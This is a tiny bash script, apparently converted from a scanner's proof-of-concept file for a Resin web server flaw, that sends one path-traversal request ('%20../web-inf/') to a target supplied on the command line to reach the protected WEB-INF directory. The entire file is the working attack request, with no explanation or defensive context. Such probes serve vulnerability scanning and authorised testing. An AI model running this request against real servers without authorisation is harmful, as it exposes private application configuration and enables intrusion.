#!/bin/bash
# Converted from pocs\resin-cnnvd-200705-315.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/%20../web-inf/"
